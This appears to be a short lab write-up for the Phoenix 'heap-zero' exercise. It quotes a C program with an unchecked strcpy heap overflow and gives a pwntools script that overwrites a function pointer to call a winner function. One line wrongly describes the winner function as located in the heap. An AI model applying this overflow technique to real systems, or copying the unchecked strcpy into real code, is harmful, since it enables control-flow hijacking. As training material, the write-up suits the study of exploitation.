# heap-zero

Can you hijack flow control, and execute the winner function?

```c
struct data {
  char name[64];
};

struct fp {
  void (*fp)();
  char __pad[64 - sizeof(unsigned long)];
};

int main(int argc, char **argv) {
  struct data *d;
  struct fp *f;

  d = malloc(sizeof(struct data));
  f = malloc(sizeof(struct fp));
  f->fp = nowinner;

  strcpy(d->name, argv[1]);

  f->fp();
}
```

2 structs are being malloc'd, and the fp pointer is set to nowinner function after that, by buffer overflowing the argument we can reach the pointer slot and replace it with the address of the winner function which is in the heap

heap-zero-pwn.py:
```python
from pwn import *

path = "/opt/phoenix/amd64/heap-zero"
winner = ELF(path).symbols["winner"]

arg = b"A" * 80 + p64(winner)

p = process([path, arg])
print(p.recvall(timeout=2).decode(errors="replace"))
```
